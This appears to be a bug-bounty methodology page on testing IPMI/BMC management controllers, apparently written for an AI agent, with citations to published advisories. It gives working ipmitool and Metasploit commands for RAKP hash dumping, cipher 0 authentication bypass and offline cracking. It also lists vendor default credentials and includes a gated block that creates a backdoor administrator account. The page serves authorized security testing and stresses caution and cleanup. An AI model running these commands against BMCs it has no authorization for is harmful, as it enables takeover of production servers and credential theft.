---
technology: "IPMI / BMC"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: hardware
evidence: "1 evidence file (see ../internal coverage ledger) — thinnest unit in the vault; upstream-weighted by policy"
source: "field-mined engagement (1) + upstream primary advisories (see provenance)"
provenance: "field-mined from 1 engagement in the evidence pool (see ../internal coverage ledger) + upstream: Rapid7 'A Penetration Tester's Guide to IPMI and BMCs' (HD Moore, 2013-07-02; cipher 0, RAKP, default-credential table, ipmitool chains), hashcat.net wiki example_hashes (mode 7300 format), OpenBMC issue tracker (channel getaccess/setaccess output shapes), accessed 2026-11-12. Dan Farmer's original research at fish2.com/ipmi is the primary source behind the Rapid7 guide. Enrichment 2026-12-03 (to FastAPI standard): added 'where the money is' triage, deepened phases with expected outputs and evidence-capture, config VULNERABLE/SECURE pairs, noise/scope discipline, coverage-closeout, CVE quick table, References trail. Sources re-verified at enrichment: NVD CVE-2013-4786 (RAKP hash disclosure, spec design flaw) + Red Hat Bugzilla 1326638 + Debian tracker; NVD CVE-2013-4784 (HP iLO cipher 0 bypass) + Rapid7 guide; AMI MegaRAC CVE-2024-54085 (Eclypsium, CISA KEV 2025-06-25); Supermicro BMC Sept-2025 advisory CVE-2025-7937 / CVE-2024-10237 / CVE-2025-6198 (Binarly/NVIDIA, firmware signature bypass); Dell DSA-2025-376 CVE-2025-22397 (iDRAC9/10 path traversal). URLs in References"
last-refresh: 2026-12-03
---

Companion page: [[ipmi|IPMI / BMC overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# IPMI / BMC Bug Bounty Methodology

**Scope:** BMC network services — IPMI on UDP (and sometimes TCP) 623, plus the vendor surface (SSH 22, HTTP/S 80/443, VNC 5900, WS-MAN 5985, UPnP 49152). **Out of scope:** Redfish/HTTP management APIs (same box, different unit), host OS itself.

**Authorization:** presumes written permission for the BMC addresses **explicitly** — clients often scope "the server" and forget the BMC. Steps flagged **DESTRUCTIVE** (creating/modifying BMC users, chassis power, SOL, firmware upload) can take down production hardware or lock owners out. Prefer the passive ladder (Phases 1–3) and stop. Every example below is single-request / low-volume: BMCs are slow embedded devices and will drop packets or wedge under concurrency, so send one probe, read the answer, decide, then the next.

## Where the money is (triage priority)

The point of a BMC finding is *impact*, and on a BMC impact is close to binary: reachable + (cipher 0 **or** a crackable RAKP hash **or** a default credential) = effective physical access to the host. Work this table top-down; the first lever that lands usually ends the engagement on that box.

| Priority | Class | Typical BMC shape | What it buys | Severity |
|---|---|---|---|---|
| 1 | **Cipher 0 auth bypass** (CVE-2013-4784 class) | `-C 0` session accepted with any password | Full IPMI command set, user creation, host power/SOL | Critical |
| 2 | **Default / unrotated creds** | `ADMIN/ADMIN`, `root/calvin`, `USERID/PASSW0RD`, etc. | Same as above, one guess | Critical |
| 3 | **RAKP hash disclosure → offline crack** (CVE-2013-4786) | BMC returns the HMAC of any named user's password pre-auth | Crackable verifier for every account; **credential reuse** on the host | High–Critical |
| 4 | **Credential-reuse pivot** | Cracked/default BMC password = host app / SSH / service-account password | Host compromise from an embedded-device finding | Critical (the real payout) |
| 5 | **Firmware-stack CVEs on the vendor surface** | AMI MegaRAC / Supermicro / iDRAC advisories (Phase 7) | Auth bypass, malicious-firmware persistence (root of trust) | High–Critical |
| 6 | **BMC reachable from a non-management segment** | UDP 623 answers from a user/DMZ/flat VLAN | Precondition for everything above; reportable alone | Medium–High |
| 7 | **Exposed vendor surface / weak TLS / unauth VNC** | lighttpd admin, Dropbear, old Supermicro VNC without auth | Direct console/KVM, info disclosure | Medium–High |

Cipher 0 and RAKP are **specification** flaws — no patch exists; the finding is reachability + proof, and the remediation is isolation. Priorities 1–4 are the IPMI protocol proper; priority 5 is the vendor/firmware stack (Phase 7), which this document cross-references rather than owns.

## Decision tree (one screen)

1. UDP 623 answers an RMCP ping → Phase 2 (version/cipher recon) → Phase 3 (RAKP hash dump, passive, no state on device) → crack offline → Phase 5 (defaults/reuse).
2. Cipher 0 accepted → Phase 4 (auth bypass; **DESTRUCTIVE** backdoor-user variant only with explicit approval — otherwise prove with `user list` and stop).
3. No 623 but TCP 80/443/22/5900 look like a BMC → Phase 6 (vendor surface + default creds) → Phase 7 (firmware-stack CVE match against the fingerprinted vendor/version).
4. Cracked/obtained creds → try them on the BMC web UI/SSH **and** on the host's applications (observed pivot) → Phase 5.
5. BMC answers from a segment that is *not* a dedicated management VLAN → that reachability is itself the headline finding regardless of which bypass lands; record the source network.

## Phase 1 — Discovery

**Precondition:** written authorization covering the BMC IP range specifically (not just "the server"). BMCs answer a single-packet UDP probe; they are slow — scan patient, throttle hard, never hammer a /24.

```bash
nmap -sU -p 623 --open 198.51.100.0/24
nmap -sV -p 22,80,443,5900,5985,49152 198.51.100.10   # vendor surface next to it
```

**Expected output** — an open / `open|filtered` 623 labelled `asf-rmcp`:

```text
PORT    STATE         SERVICE
623/udp open          asf-rmcp
```

Observed detection shape: "The scan found an open port 623 (asf-rmcp)" from an `nmap -sU` sweep — UDP-first enumeration is what finds BMCs; TCP-only scans miss the IPMI service. UDP scanning is lossy (no handshake to confirm a drop), so a single `closed`/`filtered` result is not proof of absence — re-probe a non-responder once with the Phase 2 RMCP presence-ping before concluding the port is dead.

**Evidence to capture:** the `nmap` line showing 623 open, the **source segment** you scanned from (a BMC answering from a user or DMZ VLAN is finding #6 on its own), and the adjacent TCP services `nmap -sV` fingerprinted. **Decision point:** 623 open → Phase 2; 623 silent but a lighttpd/Dropbear/iDRAC/iLO banner on TCP → skip to Phase 6.

## Phase 2 — Version and capability recon (passive)

**Precondition:** a candidate 623 from Phase 1. This step opens no session and writes no state — a single RMCP+ `Get Channel Authentication Capabilities` exchange.

```text
msfconsole
use auxiliary/scanner/ipmi/ipmi_version
set RHOSTS 198.51.100.0/24
run
```

**Expected output** (upstream shape):

```text
[*] 198.51.100.10:623 IPMI-2.0 OEMID:21317 UserAuth(auth_msg, auth_user, non_null_user, null_user) PassAuth(password, md5, md2) Level(1.5, 2.0)
```

One packet returns IPMI version, OEM id, auth types, and whether null usernames are allowed. Read it as a decision table:

- `IPMI-2.0` → RAKP applies → **Phase 3** (hash dump).
- `null_user` present → the BMC accepts an empty username; the anonymous account may be enabled — a finding on its own.
- `Level(1.5, 2.0)` → both protocol levels answer; 1.5 has no RAKP but MD5/MD2 auth, 2.0 is where cipher 0 and RAKP live.
- OEM id maps to vendor — cross-check against the TCP banners: `lighttpd`/Dropbear ≈ Supermicro-class, `iLO` ≈ HPE, `iDRAC` ≈ Dell.

**Evidence to capture:** the full version line verbatim — it records version, OEM, and auth capability in one artifact and is your report baseline. **Decision point:** IPMI-2.0 → Phases 3 **and** 4 both apply; IPMI-1.5 only → cipher 0 does not exist, go to Phase 5 (defaults) and Phase 6.

## Phase 3 — RAKP password-hash dump (passive, offline crack)

The IPMI 2.0 specification **mandates** that the BMC return a salted HMAC-SHA1/MD5 of the named user's password during RAKP (the HMAC in RAKP message 2), *before* the client authenticates. No state is written to the device. This is CVE-2013-4786 — a design flaw in the spec, not an implementation bug: Red Hat and Debian both closed their reports as "not a bug — the firmware correctly implements a faulty specification." There is no patch; any compliant IPMI 2.0 BMC is affected.

**Precondition:** IPMI-2.0 confirmed in Phase 2, and at least one valid username. Usernames leak from the same protocol (the BMC answers differently for valid vs. invalid users) and vendor defaults (Phase 5) are valid usernames by definition (`Administrator`, `root`, `ADMIN`, `USERID`).

```text
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS 198.51.100.10
run
```

**Expected output** — one hashcat-ready line per discovered user:

```text
[+] 198.51.100.10:623 - IPMI - Hash found: Administrator:<16-byte-salt>:<20-byte-HMAC-SHA1>
```

Mode **7300** is `IPMI2 RAKP HMAC-SHA1`:

```bash
hashcat -m 7300 hashes.txt /usr/share/wordlists/rockyou.txt
```

Observed chain (verbatim): `use auxiliary/scanner/ipmi/ipmi_dumphashes` → "The hash for user Administrator is retrieved" → `hashcat -m 7300 hash /usr/share/wordlists/rockyou.txt` → cracked → "It is now possible to list/create IPMI users but that's not helpful. We can try to re-use these credentials" on the host application (Zabbix) — which owned the box. **The credential-reuse pivot (Phase 5) is the point; BMC admin itself is often a dead end.**

**Decision point:** the dump is free and passive, so run it on every valid-username candidate. A crack on a rockyou-class list in one pass → Phase 5 reuse. No crack → cipher 0 (Phase 4) is the next lever, and the un-cracked hash is *still* reportable as spec-flaw reachability.

**Evidence to capture:** the dumped `user:salt:hash` line (redact to the salt/hash shape in the report — it is the password verifier), the hashcat mode and wordlist used, and — if it cracks — the plaintext held for the reuse test, never pasted into the report. Record the exact username the hash belongs to: a cracked `root` or service-account hash is the reuse lead.

## Phase 4 — Cipher 0 authentication bypass

Cipher suite 0 signals clear-text / no-integrity authentication but, as Dan Farmer found (via Rapid7), actually accepts a session with **any** password. HP iLO (CVE-2013-4784, CVSS 10), Dell, and Supermicro BMCs were all confirmed. **Precondition:** IPMI-2.0 and a valid username (RAKP in Phase 3 or defaults in Phase 5 supply one).

Detection (passive — a session-open probe, no account change):

```text
use auxiliary/scanner/ipmi/ipmi_cipher_zero
set RHOSTS 198.51.100.0/24
run
```

**Expected output:**

```text
[+] 198.51.100.10:623 - VULNERABLE: Accepted a session open request for cipher zero
```

Proof without side effects — any password works with any valid username; `user list` is read-only and is the safe demonstration:

```bash
ipmitool -I lanplus -C 0 -H 198.51.100.10 -U Administrator -P ANYTHING_PASSWORD user list
```

**Expected output** — the account table returns despite the bogus password:

```text
ID  Name         Callin  Link Auth  IPMI Msg  Channel Priv Limit
1   Administrator true    true       true      ADMINISTRATOR
2   (Empty User)  true    false      false     NO ACCESS
```

That table, obtained with a junk password, *is* the finding. **Stop here and report unless a backdoor user is explicitly authorized** — the read-only `user list` already proves full bypass and leaves no state on the device.

**DESTRUCTIVE — backdoor user (only with explicit approval; remove afterwards):**

```bash
ipmitool -I lanplus -C 0 -H 198.51.100.10 -U Administrator -P ANYTHING_PASSWORD user set name 2 backdoor
ipmitool -I lanplus -C 0 -H 198.51.100.10 -U Administrator -P ANYTHING_PASSWORD user set password 2 'password'
ipmitool -I lanplus -C 0 -H 198.51.100.10 -U Administrator -P ANYTHING_PASSWORD user priv 2 4
ipmitool -I lanplus -C 0 -H 198.51.100.10 -U Administrator -P ANYTHING_PASSWORD user enable 2
# cleanup: user disable 2 && user set name 2 '' (empty slot)
```

Upstream demo continued straight to `ssh backdoor@TARGET` landing in the iLO CLI — the BMC's SSH shares the account table.

**Evidence to capture:** the `ipmi_cipher_zero` "VULNERABLE" line plus the `user list` output obtained with the junk password (one artifact proves both detection and exploitability). If a backdoor was authorized, log the exact slot you touched and its before/after state so cleanup is verifiable, and confirm the slot is empty again at the end.

Cipher 0 is a configuration posture, not application code — the fix is to refuse the suite where the firmware allows it. The contrast a report should recommend:

```text
# VULNERABLE — cipher suite 0 enabled on the LAN channel (any password authenticates)
ipmitool -I lanplus -H 198.51.100.10 -U ADMIN -P ADMIN lan print 1
#   RMCP+ Cipher Suites : 0,1,2,3,6,7,8,11,12,...        <- "0" present = bypass live
#   Cipher Suite Priv Max: XuuuuXXXXXXXXXX                <- slot 0 = 'X' (admin) on some firmware

# SECURE — cipher 0 removed from the enabled/privileged set (vendor UI or, where supported, ipmitool)
#   RMCP+ Cipher Suites : 3,8,12,17                       <- integrity+confidentiality suites only
#   Cipher Suite Priv Max: Xaaa                            <- no admin privilege bound to a null-auth suite
```

Where the firmware offers no toggle, the only remediation is network isolation plus credential rotation — state that plainly rather than recommending a non-existent patch.

## Phase 5 — Default credentials and reuse

Verified vendor matrix (Rapid7, 2013 — still the first try list; HP is the only one that randomizes):

| Product | Default user | Default password |
|---|---|---|
| HP iLO | Administrator | factory-randomized 8 chars |
| Dell iDRAC / DRAC | root | calvin |
| IBM IMM | USERID | PASSW0RD (zero) |
| Fujitsu iRMC | admin | admin |
| Supermicro IPMI 2.0 | ADMIN | ADMIN |
| Oracle/Sun ILOM | root | changeme |
| ASUS iKVM BMC | admin | admin |

Only HP iLO randomizes the factory password (printed on a pull-tab on the chassis), so an iLO on `Administrator/<8 random chars>` is not a default-cred finding — but it is still a RAKP (Phase 3) and cipher 0 (Phase 4) target. Every other row is one guess.

**Discipline:** try each vendor default **once** per account, not a wordlist. BMCs lock out or wedge under login volume, and a handful of failed IPMI sessions can trip account lockout on the real admin — which is a service disruption you caused. One default, one observation, move on.

Then reuse: cracked/default BMC creds → host app logins, SSH, and vice versa (observed: BMC password = Zabbix admin password; an `ipmi-svc` service account on the host carried the same password).

**Decision point:** a default or cracked credential that *also* opens a host service is the Critical — it converts an embedded-device finding into host compromise. **Evidence to capture:** which credential opened which surface (BMC vs. host app vs. SSH vs. service account), kept as a mapping, so the report can state the reuse chain explicitly; never dump the password into the writeup, reference it by the account and surface it unlocked.

## Phase 6 — Vendor surface (post-auth or default-cred)

**Precondition:** a working credential (default, cracked, or cipher 0) *or* a BMC with no reachable 623 but a live TCP management surface. The read-only pair — `user list` and `channel getaccess` — is safe to run; everything that writes (`setaccess`, `chassis power` state changes, `sol activate`) is **DESTRUCTIVE** and gated on explicit sign-off.

```bash
ipmitool -I lanplus -H 198.51.100.10 -U ADMIN -P ADMIN user list          # account table
ipmitool -I lanplus -H 198.51.100.10 -U ADMIN -P ADMIN channel getaccess 1 1   # per-user: priv, link auth, IPMI msg, enable status
ipmitool -I lanplus -H 198.51.100.10 -U ADMIN -P ADMIN channel setaccess 1 2 link=on ipmi=on privilege=4   # DESTRUCTIVE
ipmitool -I lanplus -H 198.51.100.10 -U ADMIN -P ADMIN delloem lanpod   # Dell iDRAC extension
```

`channel getaccess` output fields (upstream shapes): `Maximum User IDs / Enabled User IDs / User ID / User Name / Access Available / Link Authentication / IPMI Messaging / Privilege Level / Enable Status`. Privilege 4 = ADMINISTRATOR.

Host-control primitives (all **DESTRUCTIVE**, list in report but do not run without sign-off): `chassis power status|on|off|cycle`, `sol activate` (serial console — often logged-in root), virtual media mount via the web UI.

Web/SSH/VNC on the BMC: try the same account table — lighttpd admin pages (Supermicro), iLO/iDRAC CLI over SSH, unauthenticated VNC on old Supermicro firmware.

**Evidence to capture:** the `user list` / `channel getaccess` tables (read-only proof of access level), the credential and surface used, and — if host-control primitives are in scope — only the **read-only** demonstration (`chassis power status`). Never run `chassis power on|off|cycle`, `sol activate`, or virtual-media mount on production hardware to "prove" impact; describe the primitive in the report and cite the account privilege that would reach it. Report what you *could* do from the privilege level shown, not what you did.

## Phase 7 — Firmware and vendor-stack CVEs (current-year surface)

The spec flaws (cipher 0, RAKP) have not moved since 2013, but the **firmware** running on the BMC has become the live research surface, and the 2024–2026 advisories cluster on two things: authentication bypass in the management stack, and bypass of the firmware **root of trust** (so attacker firmware persists below the OS). These advisories mostly land on the vendor's HTTP/Redfish surface — which this document scopes to a sibling unit — but they are named here because the fingerprint you already have (Phase 2 OEM id + Phase 6 vendor banner/version) is exactly what decides whether the box in front of you is affected. Match the fingerprint, then cross-reference the companion unit for the HTTP-surface exploitation.

**Method:** from Phase 2/6 you have vendor + firmware family. Pull the BMC firmware version from the vendor UI or SSH (`version`, `fwinfo`, iLO `show /map1/firmware`), then match it against the table below. A version at or below a fixed-in boundary on an exposed management interface is a reportable finding on its own; the exploitation technique belongs to the HTTP/Redfish unit.

- **AMI MegaRAC (the OEM firmware under many brands — HPE, Lenovo, ASUS, ASRock, Gigabyte):** CVE-2024-54085, a Redfish authentication bypass (CVSS v4 10.0), found by Eclypsium while reviewing the patch for the earlier CVE-2023-34329. CISA added it to the Known Exploited Vulnerabilities catalog on 2025-06-25. Affected SPx 12 < 12.7 and 13 < 13.5. If the BMC is MegaRAC-based (very common — identify via the web UI chrome and OEM id), the Redfish surface next to IPMI is the highest-value adjacent check.
- **Supermicro BMC firmware signature bypass:** CVE-2024-10237 (found by NVIDIA) let a crafted image defeat firmware signature verification; Binarly then bypassed that fix (CVE-2025-7937, Sept 2025) by manipulating the `fwmap` table of offsets/signature-status in an uploaded image, and found a sibling root-of-trust bypass (CVE-2025-6198). Fixed firmware versions are listed per-board in Supermicro's September-2025 advisory. Impact is malicious-firmware persistence — report as a root-of-trust finding, flag upload as **DESTRUCTIVE**, and never actually flash production hardware to demonstrate it.
- **Dell iDRAC9 / iDRAC10:** CVE-2025-22397 (DSA-2025-376, Medium), a path traversal usable by a high-privilege remote attacker for arbitrary file export. Fixed: iDRAC9 14G ≥ 7.00.00.181, 15G/16G ≥ 7.20.10.50, iDRAC10 ≥ 1.20.25.00. Requires high privilege, so it chains *after* a default-cred or reuse win, not before it.

The CVE quick table at the end consolidates these with the two spec flaws for report citation.

## Noise and scope discipline (what NOT to do at volume)

BMCs are fragile, slow, and frequently sit under the host's uptime SLA. The failure modes that turn a clean finding into an incident:

- **Do not brute-force logins.** One default per account (Phase 5), not a wordlist. IPMI login attempts can trip account lockout on the legitimate admin and wedge the only management path to a production host.
- **Do not flash, reset, or `sol activate` to "prove" impact.** `user list` and `channel getaccess` (read-only) already prove access; `chassis power status` is the only safe power primitive. Firmware upload (Phase 7) is never a demonstration on production.
- **Do not scan 623 aggressively across a range.** UDP has no backpressure; a hard `-sU` sweep drops the BMC's thin network stack. Throttle, and re-probe non-responders singly.
- **Do not leave a backdoor account behind.** If one was authorized (Phase 4), its slot must be emptied and verified before you close out — log before/after.
- **Do not exfiltrate host data through SOL/KVM.** A serial console often lands on a logged-in root shell; reading it beyond proving access is scope creep into the host OS, which this methodology excludes.
- **Keep every step single-request.** The whole protocol is designed around one-packet exchanges; concurrency buys nothing and risks the device.

## Disclosure notes

- RAKP and cipher 0 are **specification** flaws — there is no patch; the finding is "BMC reachable from <network X> / flat segment", with the hash dump or `user list` as proof of impact, and the remediation is isolation (dedicated management VLAN, firewall, disable cipher 0 where the vendor allows, rotate defaults).
- Report the credential-reuse impact explicitly when a BMC password opens an application (observed pattern) — that's the step from embedded-device finding to host compromise.
- Never power-cycle, reboot, or mount media on production hardware during testing; `chassis power status` (read-only) is the safe demonstration.

## Appendix A — Tool mapping (prose)

- **ipmitool** — the reference client; `-I lanplus` (IPMI 2.0), `-C 0` (cipher suite 0), `user list/set name/set password/priv/enable`, `channel getaccess/setaccess`, `chassis power`, `sol`, `delloem`.
- **Metasploit** — `auxiliary/scanner/ipmi/ipmi_version`, `ipmi_cipher_zero`, `ipmi_dumphashes` (formats output for hashcat).
- **hashcat** — mode 7300 (IPMI2 RAKP HMAC-SHA1) offline cracking; rockyou-class lists suffice for human-chosen BMC passwords.
- **nmap** — `-sU -p 623` discovery plus `-sV` across the vendor TCP surface (22/80/443/5900/5985).
- **hydra / crowbar** — SSH/web login attempts against the BMC's shared account table (throttle; BMCs are slow).

## CVE quick table (verified)

Weighted to the live surface: the two spec flaws never get patched (cite them by reachability), the firmware/management-stack rows are current-year and version-gated against the fingerprint from Phases 2/6.

| Component | CVE | Problem | Fixed |
|---|---|---|---|
| IPMI 2.0 spec (all compliant BMCs) | CVE-2013-4786 | RAKP returns a salted HMAC of any named user's password pre-auth → offline crack (hashcat -m 7300). Design flaw in the spec; no patch | none — isolate + rotate |
| HP iLO (also Dell, Supermicro) | CVE-2013-4784 | Cipher suite 0 accepts a session with any password → full IPMI command set. Spec/implementation class; no patch for the suite itself | disable cipher 0 where firmware allows; else isolate |
| AMI MegaRAC SPx (HPE/Lenovo/ASUS/ASRock/Gigabyte OEM) | CVE-2024-54085 | Redfish authentication bypass, CVSS v4 10.0; **in CISA KEV (2025-06-25)**. Create an admin user remotely. Adjacent HTTP/Redfish unit | SPx ≥ 12.7 / ≥ 13.5 (vendor builds) |
| Supermicro BMC firmware | CVE-2025-7937 | Bypass of the CVE-2024-10237 signature fix via a crafted `fwmap` table → unsigned firmware accepted (root-of-trust defeat, persistence) | per-board, Supermicro Sept-2025 advisory |
| Supermicro BMC firmware | CVE-2024-10237 | Original firmware-image signature verification bypass (found by NVIDIA) | superseded by the Sept-2025 fix |
| Supermicro BMC firmware | CVE-2025-6198 | Sibling BMC Root-of-Trust bypass (Binarly) | per-board, Supermicro Sept-2025 advisory |
| Dell iDRAC9 / iDRAC10 | CVE-2025-22397 | Path traversal → arbitrary file export; high-privilege remote (chains after a cred win), Medium | iDRAC9 14G ≥ 7.00.00.181, 15G/16G ≥ 7.20.10.50, iDRAC10 ≥ 1.20.25.00 |

The firmware rows are adjacent-unit (HTTP/Redfish) by this document's scope line, but the fingerprint that decides applicability — vendor, OEM id, firmware version — is produced in Phases 2 and 6, so match here and hand off to the companion unit for exploitation. Do not claim a MegaRAC/Supermicro/iDRAC CVE from a banner alone: confirm the firmware version against the vendor advisory's fixed-in boundary before reporting.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. For each, record the method, the result, and the boundary you did not cross so any residual-risk statement stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The BMC is reachable from a segment it should not be | 623 and the vendor TCP surface answer only from the dedicated management VLAN you were authorized to test from (Phase 1) |
| An unauthenticated party can bypass IPMI auth | cipher 0 is refused (`ipmi_cipher_zero` reports not-vulnerable) **and** null-user auth is off (Phase 2, 4) |
| Any account's password verifier can be retrieved pre-auth | RAKP dump returns no hash for any valid username — in practice impossible on a compliant IPMI 2.0 BMC, so the honest close is "hashes retrievable; none cracked on <wordlist>" (Phase 3) |
| A default or weak credential opens the BMC | one vendor default per account fails on every account, and no retrieved hash cracked (Phase 3, 5) |
| A BMC credential is reused on the host | the cracked/default BMC password opens no host app, SSH, or service account you were authorized to test (Phase 5) |
| The firmware/management stack is a known-vulnerable version | the fingerprinted vendor + firmware version is at or above every fixed-in boundary in the CVE table (Phase 7) |
| A privileged action leaves the device changed | any authorized backdoor slot is emptied and re-verified; no power/SOL/flash state was altered (Phase 4, 6) |

The claim you can rarely close from outside: whether the BMC is segmented *everywhere* it is deployed. You tested the reachability from your authorized vantage point — name the vantage, and frame network isolation as a deployment requirement on the owner, not a property you verified fleet-wide.

## References

- Rapid7 — "A Penetration Tester's Guide to IPMI and BMCs" (HD Moore, 2013-07-02; cipher 0, RAKP, default-credential matrix, ipmitool chains) — https://www.rapid7.com/blog/post/2013/07/02/a-penetration-testers-guide-to-ipmi/
- NVD — CVE-2013-4786 (IPMI 2.0 RAKP remote password-hash disclosure) — https://nvd.nist.gov/vuln/detail/CVE-2013-4786
- Red Hat Bugzilla 1326638 (CVE-2013-4786; "firmware correctly implements a faulty specification", no fix) — https://bugzilla.redhat.com/show_bug.cgi?id=1326638
- Debian security tracker — CVE-2013-4786 (design flaw in the IPMI 2.0 specification) — https://security-tracker.debian.org/tracker/CVE-2013-4786
- NVD — CVE-2013-4784 (HP iLO cipher suite 0 authentication bypass, CVSS v2 10) — https://nvd.nist.gov/vuln/detail/CVE-2013-4784
- hashcat wiki — example_hashes, mode 7300 (IPMI2 RAKP HMAC-SHA1) — https://hashcat.net/wiki/doku.php?id=example_hashes
- NVD — CVE-2024-54085 (AMI MegaRAC SPx Redfish authentication bypass, CVSS v4 10.0) — https://nvd.nist.gov/vuln/detail/CVE-2024-54085
- CISA Known Exploited Vulnerabilities catalog (CVE-2024-54085 added 2025-06-25) — https://www.cisa.gov/known-exploited-vulnerabilities-catalog
- NVD — CVE-2025-7937 (Supermicro BMC firmware signature-verification bypass; bypass of CVE-2024-10237) — https://nvd.nist.gov/vuln/detail/CVE-2025-7937
- Supermicro — BMC/IPMI security advisory, September 2025 (per-board fixed firmware versions; CVE-2025-7937, CVE-2025-6198) — https://www.supermicro.com/en/support/security_BMC_IPMI_Sept_2025
- Dell — DSA-2025-376, iDRAC9/iDRAC10 security update (CVE-2025-22397 path traversal) — https://www.dell.com/support/kbdoc/000384516
- Tenable — Nessus plugin 80101, IPMI v2.0 password hash disclosure (CVE-2013-4786, exploit available) — https://www.tenable.com/plugins/nessus/80101
